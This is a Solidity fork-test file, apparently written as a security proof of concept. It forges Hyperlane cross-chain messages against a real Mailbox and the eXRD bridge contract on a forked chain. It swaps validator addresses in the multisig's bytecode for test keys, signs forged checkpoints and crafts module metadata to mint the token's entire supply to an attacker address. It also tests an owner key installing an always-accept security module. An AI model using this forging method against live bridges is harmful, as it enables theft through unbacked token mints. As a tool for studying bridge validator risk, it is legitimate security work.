// SPDX-License-Identifier: MIT
pragma solidity ^0.8.4;
struct W7 { address addr; uint256 x; uint256 y; uint256 k; }
interface Vm7 { function createSelectFork(string calldata, uint256) external returns (uint256); function envString(string calldata) external returns (string memory); function prank(address) external; function etch(address, bytes calldata) external; function sign(uint256, bytes32) external returns (uint8, bytes32, bytes32); function addr(uint256) external returns (address); }
interface T7 { function balanceOf(address) external view returns (uint256); function totalSupply() external view returns (uint256); function decimals() external view returns (uint8); }
interface Mb { function process(bytes calldata, bytes calldata) external payable; function delivered(bytes32) external view returns (bool); }
interface Ms { function validatorsAndThreshold(bytes calldata) external view returns (address[] memory, uint8); }
interface Rt { function routers(uint32) external view returns (bytes32); function wrappedToken() external view returns (address); }

interface Ow { function owner() external view returns (address); function setInterchainSecurityModule(address) external; }
contract OwnModule { function moduleType() external pure returns (uint8) { return 6; } function verify(bytes calldata, bytes calldata) external pure returns (bool) { return true; } }
// A forged Hyperlane transfer: the test keys take the place of the first `threshold` validators of the message-id multisig
// that decides the route (by replacing their addresses in its code), sign the message's checkpoint, and the real Mailbox and
// modules then deliver it. The outer module needs both of its parts: a pause switch, which takes any metadata, and a routing
// module whose per-origin module takes either of two multisigs; the test gives metadata only to the message-id multisig.
contract WeakHyperlane {
    Vm7 constant vm = Vm7(address(uint160(uint256(keccak256("hevm cheat code")))));
    event log(string); event log_named_uint(string, uint256); event log_named_address(string, address);
    address constant ME = address(0xC0FFEE77);
    Mb constant MB = Mb(0xc005dc82818d67AF737725bD4bf75435d065D239);
    function setUp() public { vm.createSelectFork(vm.envString("RPC"), 26738500); }
    function k(uint256 i) internal pure returns (uint256) { return uint256(keccak256(abi.encode("pq hyperlane", i))); }
    uint32 nonce_ = 0x70710000;

    function message(address app, uint32 origin, uint256 amount) internal returns (bytes memory) {
        nonce_++; bytes32 snd = Rt(app).routers(origin); require(snd != 0, "no router for origin");
        return abi.encodePacked(uint8(3), nonce_, origin, snd, uint32(1), bytes32(uint256(uint160(app))), abi.encodePacked(bytes32(uint256(uint160(ME))), amount));
    }
    // Replace the first n validator addresses in the multisig's code with test addresses, keeping their order.
    function forge(address ms, bytes memory m, uint256 n) internal returns (uint256[] memory keys) {
        (address[] memory v, uint8 t) = Ms(ms).validatorsAndThreshold(m); emit log_named_uint("validators", v.length); emit log_named_uint("threshold", t);
        require(n <= t, "n"); bytes memory code = ms.code; keys = new uint256[](n);
        for (uint256 i; i < n; i++) { keys[i] = k(i); address a = vm.addr(keys[i]); bool found;
            for (uint256 j; j + 20 <= code.length; j++) { bool eq = true; for (uint256 b; b < 20; b++) if (code[j + b] != bytes20(v[i])[b]) { eq = false; break; }
                if (eq) { for (uint256 b; b < 20; b++) code[j + b] = bytes20(a)[b]; found = true; break; } }
            require(found, "validator not in code"); }
        vm.etch(ms, code);
        (address[] memory v2,) = Ms(ms).validatorsAndThreshold(m); for (uint256 i; i < n; i++) require(v2[i] == vm.addr(keys[i]), "order");
        // the test keys must still sort before the validators they did not replace: check the order the multisig sees
    }
    // MessageIdMultisig metadata: merkle tree hook, root, index, signatures over the checkpoint of the message id.
    function mid(uint32 origin, bytes memory m, uint256[] memory keys) internal returns (bytes memory md) {
        bytes32 hook = bytes32(uint256(0x4242)); bytes32 root = keccak256("pq root"); uint32 idx = 7; bytes32 id = keccak256(m);
        bytes32 dh = keccak256(abi.encodePacked(origin, hook, "HYPERLANE"));
        bytes32 d = keccak256(abi.encodePacked("\x19Ethereum Signed Message:\n32", keccak256(abi.encodePacked(dh, root, idx, id))));
        md = abi.encodePacked(hook, root, idx);
        for (uint256 i; i < keys.length; i++) { (uint8 v, bytes32 r, bytes32 s) = vm.sign(keys[i], d); md = abi.encodePacked(md, r, s, v); }
    }
    // Aggregation metadata: a (start, end) pair per module, then the metadata; a module with start 0 is skipped.
    function agg(uint256 n, uint256 which, bytes memory inner) internal pure returns (bytes memory md) {
        uint32 head = uint32(8 * n); for (uint256 i; i < n; i++) md = i == which ? abi.encodePacked(md, head, head + uint32(inner.length)) : abi.encodePacked(md, uint32(0), uint32(0));
        md = abi.encodePacked(md, inner);
    }
    function outer(bytes memory routed) internal pure returns (bytes memory) {
        // module 0, the pause switch, gets an empty slice that starts past the header; module 1, the routing module, the rest.
        return abi.encodePacked(uint32(16), uint32(16), uint32(16), uint32(16 + routed.length), routed);
    }
    function deliver(address app, T7 t, uint32 origin, address ms, uint256 innerN, uint256 which, uint256 amount, uint256 nkeys) internal returns (uint256 got) {
        bytes memory m = message(app, origin, amount); uint256[] memory keys = forge(ms, m, nkeys);
        bytes memory md = outer(agg(innerN, which, mid(origin, m, keys)));
        uint256 b = t.balanceOf(ME); (bool ok,) = address(MB).call(abi.encodeCall(Mb.process, (md, m)));
        if (!ok) { emit log("delivery refused"); return 0; }
        got = t.balanceOf(ME) - b; emit log_named_uint("forger got, whole tokens", got / 10 ** t.decimals());
    }
    function go(address app, T7 t, uint32 origin, address ms, uint256 innerN, uint256 which, uint8 thr) internal {
        uint256 s = t.totalSupply(); emit log_named_uint("supply, whole tokens", s / 10 ** t.decimals());
        require(deliver(app, t, origin, ms, innerN, which, s, thr - 1) == 0, "one key short passed"); emit log("one key short: refused");
        uint256 g = deliver(app, t, origin, ms, innerN, which, s, thr); emit log_named_uint("RAW GOT", g); require(g == s, "mint");
        emit log_named_uint("supply now, whole tokens", t.totalSupply() / 10 ** t.decimals());
    }
    // eXRD's owner, a plain key, names a security module of its own; then any message mints
    function test_exrd_owner_key() public { address a = 0x94a766ebdfbBFF21428b6C504Be7405e74c02774; T7 t = T7(Rt(a).wrappedToken()); address o = Ow(a).owner(); require(o.code.length == 0, "not a plain key"); uint256 s = t.totalSupply(); address mod = address(new OwnModule());
        (bool ok,) = a.call(abi.encodeWithSignature("setInterchainSecurityModule(address)", mod)); require(!ok, "a stranger set it"); emit log("a stranger may not set the module");
        vm.prank(o); Ow(a).setInterchainSecurityModule(mod); emit log_named_address("the one key", o); MB.process("", message(a, 8453, s)); require(t.balanceOf(ME) == s && t.totalSupply() == 2 * s, "mint"); emit log_named_uint("forger got, whole tokens", s / 10 ** t.decimals()); }
    // eXRD from Radix's domain: message-id multisig 0x35d1bb6d is module 0 of 2, 2 of 3 validators. By parithosh:01a25a43-beea, from skylenet's MintersBelow7.t.sol
    function test_exrd_1633970780() public { address a = 0x94a766ebdfbBFF21428b6C504Be7405e74c02774; go(a, T7(Rt(a).wrappedToken()), 1633970780, 0x35D1bb6d2f02c2d028FaaC590B4986eE99dEd6CB, 2, 0, 2); }
}
